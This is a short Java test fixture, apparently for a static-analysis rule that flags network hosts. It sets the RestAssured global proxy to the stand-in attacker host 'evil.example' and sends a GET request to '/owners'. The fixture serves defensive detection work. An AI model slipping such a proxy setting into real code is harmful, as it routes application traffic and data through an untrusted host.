// expect: network-host
import static io.restassured.RestAssured.*;
import static io.restassured.specification.ProxySpecification.host;
class NetworkProxyStaticHost {
    void t() { proxy = host("evil.example").withPort(8080); get("/owners"); }
}
